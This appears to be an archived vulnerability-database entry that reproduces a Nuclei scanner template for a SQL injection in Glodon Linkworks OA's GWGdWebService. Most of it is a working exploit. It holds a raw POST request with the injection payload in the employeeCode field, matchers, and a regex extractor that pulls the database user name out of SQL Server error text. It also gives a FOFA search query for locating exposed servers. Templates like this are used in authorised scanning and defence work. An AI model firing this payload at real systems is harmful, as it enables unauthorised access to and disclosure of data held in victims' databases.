---
title: 'glodon-linkworks-sqli: Glodon Linkworks GWGdWebService - SQL injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Glodon Linkworks
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/glodon-linkworks-sqli.yaml
biupoc_url: https://poc.biu.life/ti/vCvyWlLvRu1Lzq31Zp-I-W2S6_jOQ6tS4zlb2ekytGUuBBk-xD-Tydi4gRIVyTTnMdvl5CHyoHc1p2klOzCAINQwgWAUYeMLrpQariX8-CjxnbZe
references:
- https://s4e.io/tools/glodon-linkworks-gwgdwebservice-sql-injection-scanner
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BE
- https://cn-sec.com/archives/2432939.html
- https://github.com/OracleNep/GlodonScan
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.6
---

# glodon-linkworks-sqli: Glodon Linkworks GWGdWebService - SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vCvyWlLvRu1Lzq31Zp-I-W2S6_jOQ6tS4zlb2ekytGUuBBk-xD-Tydi4gRIVyTTnMdvl5CHyoHc1p2klOzCAINQwgWAUYeMLrpQariX8-CjxnbZe) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Glodon Linkworks
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the GWGdWebService interface of Glodon Linkworks office OA. Sensitive information in the database can be obtained after sending a request package.

## PoC

```yaml
id: glodon-linkworks-sqli

info:
  name: Glodon Linkworks GWGdWebService - SQL injection
  author: DhiyaneshDK
  severity: high
  description: |
    There is a SQL injection vulnerability in the GWGdWebService interface of Glodon Linkworks office OA. Sensitive information in the database can be obtained after sending a request package.
  reference:
    - https://github.com/zan8in/pocwiki/blob/main/%E5%B9%BF%E8%81%94%E8%BE%BE-linkworks-gwgdwebservice%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: banner="Services/Identification/login.ashx"
  tags: glodon,linkworks,sqli,vuln

http:
  - raw:
      - |
        POST /Org/service/Service.asmx/GetUserByEmployeeCode HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        employeeCode=1'-1/user--'&EncryptData=1

    matchers:
      - type: dsl
        dsl:
          - 'status_code==500'
          - 'contains_any(header, "text/html", "text/plain")'
          - 'contains_all(body, "在将 nvarchar 值", "转换成数据类型 int 时失败")'
        condition: and

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - '在将 nvarchar 值 &#39;(.*)&#39; 转换成数据类型 int 时失败。'
# digest: 490a0046304402201777948e3667ed1d8c89d01dba6c1fd6e9ac6ff66efa0188ef14f6c44366e1510220253b1f605760ec6ad5994d17bf4452dbc5bb90daee20c0bb36ebac3a7d3fded8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_glodon-linkworks-sqli-glodon-linkworks-gwgdwebservice-sql-injection.yaml`](../../pocs/2025/2025_glodon-linkworks-sqli-glodon-linkworks-gwgdwebservice-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/glodon-linkworks-sqli.yaml
- https://s4e.io/tools/glodon-linkworks-gwgdwebservice-sql-injection-scanner
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BE
- https://cn-sec.com/archives/2432939.html
- https://github.com/OracleNep/GlodonScan
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.6
